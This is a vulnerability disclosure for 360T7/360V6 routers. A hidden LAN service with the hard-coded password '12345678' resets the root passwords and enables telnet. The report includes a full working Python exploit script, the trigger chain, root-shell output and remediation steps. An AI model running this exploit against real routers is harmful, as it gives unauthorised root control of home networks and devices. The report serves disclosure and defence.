# 360 Home Router (360T7 / 360V6) reworksrv Hidden Maintenance Service — Hardcoded Password Leads to Root Command Execution

Vulnerability type: Hard-coded credentials / unauthenticated command execution (CWE-798 / CWE-306 / CWE-78)

Product: 360 home router (360T7 / 360V6)

Affected version: 360T7 and 360V6 production firmware (360T7 public upgrade firmware image SHA-256 `8eb71cdc151fa1b2cfcb560ecf38aea35e12f16ed12bd98ce2b53c35cbfba820`; 360V6 is the same-generation ARM32 platform and also starts reworksrv when `network.quicksetup.status` is empty or 0 — same issue). No matching CVE or security advisory was found.

Prerequisites: the attacker can reach the router LAN side (same segment as br-lan) and connect to TCP 8787; no account is required. The reproduction is a local firmware emulation (qemu-aarch64-static + proot, target 127.0.0.1); on physical devices the telnet port is 23 (changed to 2323 in the lab, see reproduction notes).

Proof-of-concept video: [360t7-reworksrv.mp4](./360t7-reworksrv.mp4) (original submission attachment `演示视频\1-reworksrv隐藏维护服务硬编码口令导致root命令执行.mp4`)

# Vendor proof:

360 official website: https://www.360.cn/

Sample analysed: 360T7 public upgrade firmware image, SHA-256 `8eb71cdc151fa1b2cfcb560ecf38aea35e12f16ed12bd98ce2b53c35cbfba820` (unblob identified UBI → unsquashfs extracted SquashFS; AArch64/musl; web stack nginx 1.20.1 + custom Boa). 360T7 uses the MT7981 platform; 360V6 is the same-generation ARM32 platform. The firmware image is included in this repository at `firmware/360T7-v4.2.4.8002_upgrade.bin`.

## 1. Vulnerability Description

360T7 / 360V6 production firmware starts a hidden maintenance service `reworksrv` on br-lan (TCP 8787) whose only authentication password is the hard-coded `12345678`. After a successful authentication, sending the command `rework` makes the service execute `devinfo unset mptdone` and call `/etc/init.d/mpt start`; that script resets the `root` and `360_user` passwords to `12345678` and starts `telnetd`. Any host on the LAN can then telnet in as root without any account, fully controlling the router and using it as an internal-network pivot.

The service is started unconditionally by `/etc/init.d/mpt` line 40 (when the firmware version string does not contain `TEST`), and the firewall lan zone is `input ACCEPT`, so port 8787 is reachable from every host on the LAN; 360V6 starts it when `network.quicksetup.status` is empty or `0` — the same issue.

### 1.1 reworksrv: hard-coded password and authentication comparison

Locations in `/usr/sbin/reworksrv` (AArch64 disassembly offsets):

- the password string `12345678` is at file offset `0x1ed8`;
- the length check is at `0x1a9c` (`cmp x0,#8`, exactly 8 bytes, no newline);
- the comparison follows `0x1ab0` (`add x1,x1,#0xed8`), and `0x1abc` calls the compare function.

### 1.2 `rework` command → `system()` calls

`/usr/sbin/reworksrv` executes the following at offsets `0x1cd8` and `0x1ce8`:

```c
// /usr/sbin/reworksrv  (AArch64, offsets 0x1cd8 / 0x1ce8)
system("devinfo unset mptdone");   // 0x1cd8: add x0,x0,#0xf14 ; blr x22
system("/etc/init.d/mpt start");   // 0x1ce8: add x0,x0,#0xf2a ; blr x22
```

The "rework" command set is fixed, but it is enough to clear the `mptdone` flag and restart the `mpt` script.

### 1.3 `/etc/init.d/mpt`: resets passwords and starts telnetd

The `mpt` script (branch branch, lines 12-29) does:

- `passwd 360_user` and `passwd root` logic, setting both accounts' passwords to `12345678`;
- `service_start /usr/sbin/telnetd -l /bin/login.sh` to start telnetd.

### 1.4 Start condition and firewall

- `/etc/init.d/mpt` line 40 starts `reworksrv` **unconditionally** when the firmware version string does not contain `TEST`;
- the firewall lan zone is `input ACCEPT`, so LAN hosts can reach 8787 and telnet;
- 360V6 starts it when `network.quicksetup.status` is empty or `0` — same issue.

### 1.5 Full trigger chain

```
Any host on the LAN (no account)
  │  TCP connect <router-lan-ip>:8787
  ▼
/usr/sbin/reworksrv  →  "Please enter password!!!"
  │  send 8 bytes 12345678 (no newline) → 0x1a9c length check → 0x1abc compare passes
  ▼
"login successed!"
  │  send "rework" → 0x1cd8 system("devinfo unset mptdone")
                    → 0x1ce8 system("/etc/init.d/mpt start")
  ▼
/etc/init.d/mpt:
  │  passwd 360_user / passwd root → 12345678
  │  service_start /usr/sbin/telnetd -l /bin/login.sh
  ▼
"rework successed!"; telnetd now listens on port 23 (2323 in the lab)
  ▼
telnet root / 12345678 → BusyBox ash → id → uid=0(root)
```

## Exploit Script

`PoC\exp.py` (original script, Python 3.8+, standard library only):

```python
#!/usr/bin/env python3
"""360T7 / 360V6 reworksrv 隐藏维护服务 PoC（授权目标 / 本地实验环境）

链路：
  1. TCP <target>:8787，服务端提示 Please enter password!!!
  2. 发送硬编码口令 12345678（正好 8 字节，不带换行）
  3. 发送 rework -> devinfo unset mptdone + /etc/init.d/mpt start
  4. mpt 将 root/360_user 口令重置为 12345678 并启动 telnetd
  5. telnet 以 root/12345678 登录，执行 id

用法：
  python exp.py <router-lan-ip> --authorized
  python exp.py 127.0.0.1 --authorized --telnet-port 2323   # 本地实验环境
"""

import argparse
import re
import socket
import sys
import time

IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
ANSI = re.compile(rb"\x1b\][^\x07]*\x07|\x1b\[[0-9;?]*[A-Za-z]")


def recv_text(sock, timeout=10.0):
    sock.settimeout(timeout)
    try:
        return sock.recv(4096)
    except socket.timeout:
        return b""


def strip_iac(raw):
    out = bytearray()
    i = 0
    while i < len(raw):
        if raw[i] == IAC and i + 1 < len(raw):
            cmd = raw[i + 1]
            if cmd in (WILL, WONT, DO, DONT) and i + 2 < len(raw):
                i += 3
                continue
            if cmd == SB:
                end = raw.find(bytes([IAC, SE]), i + 2)
                i = end + 2 if end >= 0 else len(raw)
                continue
            i += 2
            continue
        out.append(raw[i])
        i += 1
    return bytes(out)


def show(label, raw):
    text = ANSI.sub(b"", strip_iac(raw)).replace(b"\x00", b"").decode("utf-8", "replace").strip()
    print("[%s] %s" % (label, text))


def reworks(host, port, password, timeout):
    sock = socket.create_connection((host, port), timeout=5)
    banner = recv_text(sock, timeout)
    show("banner", banner)
    if b"Please enter password" not in banner:
        sock.close()
        return False, False

    sock.sendall(password.encode())  # 协议要求正好 8 字节，不能带换行
    auth = recv_text(sock, timeout)
    show("auth", auth)
    if b"login successed" not in auth:
        sock.close()
        return False, False

    sock.sendall(b"rework")
    resp = recv_text(sock, timeout)
    show("rework", resp)
    sock.close()
    return True, b"rework successed" in resp


def telnet_read_until(sock, marker, timeout, count=1):
    buf = b""
    deadline = time.time() + timeout
    while buf.count(marker) < count and time.time() < deadline:
        sock.settimeout(max(0.1, deadline - time.time()))
        try:
            data = sock.recv(4096)
        except socket.timeout:
            break
        if not data:
            break
        buf += data
        reply = bytearray()
        i = 0
        while i < len(data):
            if data[i] == IAC and i + 1 < len(data):
                cmd = data[i + 1]
                if cmd in (WILL, WONT) and i + 2 < len(data):
                    reply += bytes([IAC, DONT, data[i + 2]])
                    i += 3
                    continue
                if cmd in (DO, DONT) and i + 2 < len(data):
                    reply += bytes([IAC, WONT, data[i + 2]])
                    i += 3
                    continue
                if cmd == SB:
                    end = data.find(bytes([IAC, SE]), i + 2)
                    i = end + 2 if end >= 0 else len(data)
                    continue
                i += 2
                continue
            i += 1
        if reply:
            sock.sendall(bytes(reply))
    return buf


def telnet_login(host, port, username, password, timeout):
    sock = socket.create_connection((host, port), timeout=5)
    prompt = telnet_read_until(sock, b"login:", timeout)
    show("telnet-login", prompt)
    if b"login:" not in prompt:
        sock.close()
        return ""

    sock.sendall(username.encode() + b"\r\n")
    pw_prompt = telnet_read_until(sock, b"Password:", timeout)
    show("telnet-password", pw_prompt)
    if b"Password:" not in pw_prompt:
        sock.close()
        return ""

    sock.sendall(password.encode() + b"\r\n")
    time.sleep(1.0)
    sock.sendall(b"id; echo __UID_DONE__\r\n")
    # 命令会被 pty 回显一次，marker 至少出现两次才算拿到真实输出
    out = telnet_read_until(sock, b"__UID_DONE__", timeout, count=2)
    sock.close()
    text = ANSI.sub(b"", strip_iac(out)).decode("utf-8", "replace").replace("\r", "")
    print("[telnet-shell]")
    for line in text.splitlines():
        if line.strip():
            print("  " + line.strip())
    return text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target", help="router LAN IP (授权目标或本地实验环境)")
    ap.add_argument("--reworks-port", type=int, default=8787)
    ap.add_argument("--telnet-port", type=int, default=23)
    ap.add_argument("--password", default="12345678")
    ap.add_argument("--username", default="root")
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--authorized", action="store_true",
                    help="我拥有该设备或已获得书面授权")
    args = ap.parse_args()

    if not args.authorized:
        sys.exit("refusing: 仅限自有/书面授权目标或本地实验环境，需显式 --authorized")

    try:
        auth_ok, rework_ok = reworks(args.target, args.reworks_port,
                                     args.password, args.timeout)
        if not auth_ok:
            print("HARDCODED_AUTH=0")
            return 1
        print("HARDCODED_AUTH=1")
        print("REWORK_OK=%d" % (1 if rework_ok else 0))

        shell = telnet_login(args.target, args.telnet_port,
                             args.username, args.password, args.timeout)
        login_ok = "Password:" in shell or "uid=" in shell or "#" in shell
        root_ok = "uid=0(root)" in shell
        print("TELNET_LOGIN_OK=%d" % (1 if login_ok else 0))
        print("UID_0_ROOT=%d" % (1 if root_ok else 0))
        return 0 if (rework_ok and login_ok and root_ok) else 1
    except Exception as exc:  # noqa: BLE001
        print("FAIL=%s: %s" % (type(exc).__name__, exc))
        return 1


if __name__ == "__main__":
    sys.exit(main())
```

Minimal reproduction (local firmware emulation, target 127.0.0.1):

```
python3 exp.py 127.0.0.1 --authorized --telnet-port 2323
```

Expected output (same as the recording / terminal screenshot):

```
[banner] Please enter password!!!
[auth] login successed!
[rework] rework successed!
HARDCODED_AUTH=1
REWORK_OK=1
[telnet-login] ...
[telnet-password] Password:
[telnet-shell]
  BusyBox v1.33.2 ... built-in shell (ash)
  root@...:~# id; echo __UID_DONE__
  uid=0(root) gid=0(root) groups=4(adm),...
  __UID_DONE__
TELNET_LOGIN_OK=1
UID_0_ROOT=1
```

(On physical devices use the default `--telnet-port` 23; the script defaults to password `12345678` and username `root`.)

# Code Analysis

## 1. Data flow

```
Any host on the LAN
  │  TCP <router-lan-ip>:8787
  ▼
/usr/sbin/reworksrv (hidden maintenance service started by the mpt script)
  │  banner: "Please enter password!!!"
  │  receive 8 bytes 12345678 (no newline; 0x1a9c cmp x0,#8; 0x1ab0/0x1abc compare)
  │     ← password hard-coded at file offset 0x1ed8
  ▼
"login successed!" → receive "rework"
  │  0x1cd8: system("devinfo unset mptdone")
  │  0x1ce8: system("/etc/init.d/mpt start")
  ▼
/etc/init.d/mpt (branch branch, lines 12-29)
  │  passwd 360_user → 12345678
  │  passwd root     → 12345678
  │  service_start /usr/sbin/telnetd -l /bin/login.sh
  ▼
telnetd listens on 23 (2323 in the lab)
  ▼
telnet root / 12345678 → BusyBox ash → id → uid=0(root)
```

## 2. Service startup and reachability

- `/etc/init.d/mpt` line 40 starts reworksrv unconditionally when the firmware version string does not contain `TEST` (all production firmware is affected);
- the firewall lan zone is `input ACCEPT` (360V6 starts it when `network.quicksetup.status` is empty or 0 — same issue);
- therefore any host on the LAN (guest Wi-Fi, a compromised IoT device, etc.) can reach TCP 8787.

## 3. Why the authentication design is unacceptable

- The password `12345678` is a globally shared hard-coded string (at `/usr/sbin/reworksrv` offset `0x1ed8`): identical on every device of the same model, unchangeable, and readable directly from the firmware;
- the protocol only performs a fixed 8-byte comparison (`cmp x0,#8`) with no rate limiting and no source-address restriction;
- the `rework` command set is fixed, but its two `system()` calls are enough to make the mpt script reset the root/360_user passwords and enable telnetd — equivalent to handing a root shell to anyone on the LAN;
- weak MD5-crypt hashes in the firmware's `/etc/shadow` are also open to offline cracking (`12345678` is the reset value).

## 4. Impact

After obtaining a root shell the attacker can read and write the whole firmware configuration (Wi-Fi passwords, PPPoE/broadband credentials, UPnP/DMZ rules, firmware-upgrade checks, etc.), install a persistent backdoor, or use the router as an internal-network pivot. Every party on the LAN (including guest networks and compromised IoT devices) is an attack surface.

## 5. Root cause

1. `/usr/sbin/reworksrv` uses the globally shared hard-coded password `12345678` as its only authentication;
2. `/etc/init.d/mpt` lines 12-29 reset `root`/`360_user` with the hard-coded password and start telnetd; line 40 starts reworksrv unconditionally in production firmware;
3. the lan zone is `input ACCEPT`, leaving 8787 and 23 open to the whole LAN;
4. the firmware `/etc/shadow` keeps weak MD5-crypt hashes.

## 6. Remediation

1. Remove `/usr/sbin/reworksrv`; if it must remain for the production line, use a per-device key or one-time signed token and bind it to a local Unix socket only.
2. Remove the `passwd root` / `passwd 360_user` hard-coded logic at `/etc/init.d/mpt` lines 12-29; generate a random password on first boot or force the user to set one.
3. Remove the unconditional start of reworksrv at `/etc/init.d/mpt` line 40, or start it only in an explicit factory mode, for a limited time, with audit logging.
4. Disable telnetd; use SSH without password authentication for remote maintenance; debugging modes need explicit authorization, time limits and auditing.
5. Remove the weak MD5-crypt hashes from `/etc/shadow` and randomize all system account passwords on first boot.
6. Block TCP 8787 and 23 in the lan/guest firewall; check the WAN side for 8787 port forwarding, DMZ or UPnP mappings.

# Affected Versions and Distribution Verification

| Item | Value |
|------|-------|
| Product | 360 home router (360T7 / 360V6) |
| Vendor | 360 Security Technology Inc. (360) |
| Sample analysed | 360T7 public upgrade firmware image, SHA-256 `8eb71cdc151fa1b2cfcb560ecf38aea35e12f16ed12bd98ce2b53c35cbfba820`; unblob identified UBI, unsquashfs extracted SquashFS; AArch64/musl; web stack nginx 1.20.1 + custom Boa. Included at `firmware/360T7-v4.2.4.8002_upgrade.bin` |
| Same-issue model | 360V6 (same-generation ARM32 platform; start condition `network.quicksetup.status` empty or 0) |
| Public status | No matching CVE or security advisory found (NVD search for `reworksrv` / `360T7`: 0 results; GitHub search for `reworksrv`: 0 results) |
| Hidden service | `/usr/sbin/reworksrv`, listens on TCP 8787 on br-lan, hard-coded password `12345678` (file offset `0x1ed8`) |
| Start condition | `/etc/init.d/mpt` line 40: starts reworksrv unconditionally when the firmware version string does not contain `TEST`; lan zone `input ACCEPT` |
| Reproduction environment | Ubuntu (x86_64) + qemu-aarch64-static (user-mode) + proot 5.4 running the firmware userland, target 127.0.0.1; an unprivileged user cannot bind port 23, so the mpt telnetd argument was changed to `-p 2323` |
| Measured result | 8787 returned `login successed!`, `rework` returned `rework successed!`, then telnet logged in as `root/12345678` and `id` returned `uid=0(root)`; exp.py exit code 0; `HARDCODED_AUTH=1`, `REWORK_OK=1`, `TELNET_LOGIN_OK=1`, `UID_0_ROOT=1` |

> [Figure: python3 exp.py — hard-coded password → rework → root login (real terminal, ok=true / exit=0; HARDCODED_AUTH=1 / REWORK_OK=1 / TELNET_LOGIN_OK=1 / UID_0_ROOT=1)]
>
> ![evidence-01-terminal](./360-router-reworksrv-hardcoded-password-root-RCE_EN.assets/evidence-01-terminal.png)

Conclusion: 360T7 / 360V6 production firmware exposes reworksrv (8787) on the LAN with the globally hard-coded password `12345678`; after authentication, `rework` resets the root/360_user passwords to `12345678` and starts telnetd. The chain was reproduced end-to-end in local firmware emulation; no public CVE/advisory exists.

# Reproduction Steps and Evidence

Reproduction environment notes (lab adaptations; none change the vulnerability logic):

1. The userland has no br-lan interface: the interface name literal `br-lan` in reworksrv was changed to `lo` (only changes the listen address);
2. The userland has no `/proc/mtd`: a stateful `devinfo` stub was provided (`mptdone` initially 1, empty after unset) to emulate the device NVRAM;
3. An unprivileged user cannot bind port 23: the telnetd start argument in mpt was changed to `-p 2323`;
4. proot overlays the guest's `/etc/passwd` and `/etc/group` with the host's by default: the lab explicitly bind-mounted the firmware rootfs copies of those files.

Apart from these adaptations, `reworksrv`, `/etc/init.d/mpt`, `passwd` and `telnetd` are the original firmware binaries and scripts.

1. After starting the local firmware emulation environment, run:

```
python3 exp.py 127.0.0.1 --authorized --telnet-port 2323
```

2. TCP 8787 returns `Please enter password!!!`; sending the 8-byte password `12345678` (the protocol does not use a newline) returns `login successed!`.

3. Sending `rework` returns `rework successed!`; `mpt` resets the `root` and `360_user` passwords to `12345678` and starts telnetd.

4. telnet login: username `root`, password `12345678`, entering BusyBox ash; running `id` returns `uid=0(root)`.

5. Measured result lines: `HARDCODED_AUTH=1`, `REWORK_OK=1`, `TELNET_LOGIN_OK=1`, `UID_0_ROOT=1`; script exit code 0.

On physical devices the telnet port is 23; in the lab an unprivileged user cannot bind ports below 1024, so the mpt telnetd argument was changed to `-p 2323`. Physical-device verification requires an owned or written-authorised 360T7/360V6, a test host on the LAN side, and recording the device's original state before testing.

> [Figure: complete terminal chain — banner → password auth → rework → telnet root login → id=uid=0(root) → exit code 0]
>
> ![evidence-01-terminal](./360-router-reworksrv-hardcoded-password-root-RCE_EN.assets/evidence-01-terminal.png)

**Evidence files**:

```
PoC\exp.py                                   reproduction script (original submission 漏洞exp\exp.py)
PoC\README.txt                               script notes
360t7-reworksrv.mp4                          reproduction recording (original submission)
firmware/360T7-v4.2.4.8002_upgrade.bin       analysed firmware image (SHA-256 8eb71cdc...ba820)
360-router-reworksrv-hardcoded-password-root-RCE_EN.md            this report
360-router-reworksrv-hardcoded-password-root-RCE_EN.assets\       screenshots
```

# References

1. 360 official website: https://www.360.cn/

2. CWE-798: Use of Hard-coded Credentials: https://cwe.mitre.org/data/definitions/798.html

3. CWE-306: Missing Authentication for Critical Function: https://cwe.mitre.org/data/definitions/306.html

4. CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection'): https://cwe.mitre.org/data/definitions/78.html
